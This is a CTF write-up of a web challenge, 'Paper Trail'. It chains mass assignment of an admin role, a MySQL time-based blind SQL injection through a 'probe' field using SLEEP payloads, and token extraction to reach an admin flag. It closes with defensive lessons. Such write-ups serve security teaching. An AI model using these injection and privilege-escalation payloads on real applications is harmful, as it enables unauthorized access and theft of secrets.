# Paper Trail — BYPASS CTF Writeup

| | |
|---|---|
| **Category** | Web Exploitation |
| **Points** | 250 |
| **Author** | `devjr` |
| **Flag** | `bypass{f5b39799929fb13f268d5c13}` |

> Vantage Markets is a small paper-trading demo -- sign up, buy and sell. Everything you can do in the UI, you can also do with a slightly different request. Somewhere past the login wall is a settings page that isn't meant for people like you.

## TL;DR

The chain is **mass assignment → time-based blind SQL injection → token-based privilege escalation**:

1. Register with `role:"admin"` in the JSON body (the UI never sends it). The admin account is created but **inactive**.
2. `/api/activation-probe` concatenates its `probe` field into SQL — a MySQL time-based blind injection, used as a read oracle.
3. Extract your own account's `activation_token` from the `users` table via the blind SQLi.
4. `POST /api/activate` with the token → account active → log in as admin → read `/api/admin/flag`.

---

## 1. Recon

The app is a single-page site served over HTTPS. The login page's inline script reveals the auth API:

- `POST /api/login`, `POST /api/register`
- `POST /api/activation-probe` — polled automatically after a failed login, with a suspicious body: `{ username, probe: '1=1' }`

Registering a normal account and logging in works immediately and returns `role: "user"`. The dashboard script exposes `/api/me`, `/api/stocks`, `/api/positions`, `/api/positions/open|close`, `/api/logout`.

Probing for the "settings page" hinted in the description:

- `GET /settings.html` → **200**. Its script reveals the flag source:
  ```js
  if (me.role === 'admin') {
    const flagRes = await fetch('/api/admin/flag');
    ...
  }
  ```
- `GET /api/admin/flag` → **403 `{"error":"forbidden"}`** (server-enforced, not just a hidden UI element).

So the flag requires a genuine **admin session**. The role lives in an HttpOnly server-side session cookie, so it can't be tampered client-side.

## 2. Mass assignment → inactive admin

The register endpoint honors an extra `role` field the UI never sends:

```json
POST /api/register  { "username":"…", "email":"…", "password":"…", "role":"admin" }
→ { "status":"registered", "message":"Account created. Admin accounts require activation before first use." }
```

Logging in then fails with **403 `{"error":"account not active"}`**. So admin accounts are created with `active = 0`. Mass-assigning `active`/`status`/`approved`/etc. at registration did **not** work — only `role` is honored.

## 3. Time-based blind SQLi in activation-probe

The front end polls `/api/activation-probe` with `{ username, probe: '1=1' }`. Testing the `probe` field:

| probe | response time |
|---|---|
| `1=1` | ~300 ms |
| `1=1 AND SLEEP(3)` | **~3400 ms** |
| `1=1 OR SLEEP(3)` | ~280 ms |

`AND SLEEP(3)` sleeps once → the probe is injected into **MySQL** in a context like:

```sql
... WHERE username = '<username>' AND (<probe>)
```

The endpoint always returns `{"status":"ok"}` (errors swallowed) and performs no write (plain `1=1` never activated an account), so it's a **read-only blind oracle**.

**Oracle** (binary search per character):
```js
probe = `1=1 AND IF((<COND>), SLEEP(0.8), 0)`   // slow ⇒ COND true
```

Enumerating the schema:
- Tables: `users`, `stocks`, `positions`
- `users` columns: `id, username, email, password_hash, role, …, activation_token, balance, created_at`

Two takeaways: passwords are **hashed** (no plaintext login shortcut), and there's an **`activation_token`** column — the intended activation secret.

## 4. Extract the token and escalate

`POST /api/activate {username, token}` exists and returns `{"activated":false}` for a wrong token. So: extract my own admin account's `activation_token` via the blind SQLi, then use it.

```js
EXPR = (SELECT activation_token FROM users WHERE username='<my admin>')
```

- `LENGTH(EXPR)` → **32**
- Per-character `ASCII(SUBSTRING(EXPR,i,1))` binary search (with majority-of-3 sampling to beat timing noise, and characters searched in parallel for speed).

Recovered token: `92fa34310986365eb3d1278bf976a8b1`

Then:
```
POST /api/activate   {username, token:"92fa…a8b1"}  → {"activated":true}
POST /api/login      {username, password}           → {"role":"admin"}
GET  /api/admin/flag                                → {"flag":"bypass{f5b39799929fb13f268d5c13}"}
```

## Flag

```
bypass{f5b39799929fb13f268d5c13}
```

## Takeaways

- **Mass assignment:** never trust client-supplied fields (`role`) at registration; whitelist them server-side.
- **"Slightly different request":** the `activation-probe` body took a raw SQL fragment — classic injection via a field the UI only ever fills with a constant.
- **Blind SQLi is still full read access.** Even with every response identical, `SLEEP()` turns it into a boolean oracle; secrets like `activation_token` are dumpable char by char.
- **Defense in depth failed twice:** mass assignment created the admin, and SQLi leaked the token that was supposed to gate it. Parameterize queries and never concatenate request data into SQL.
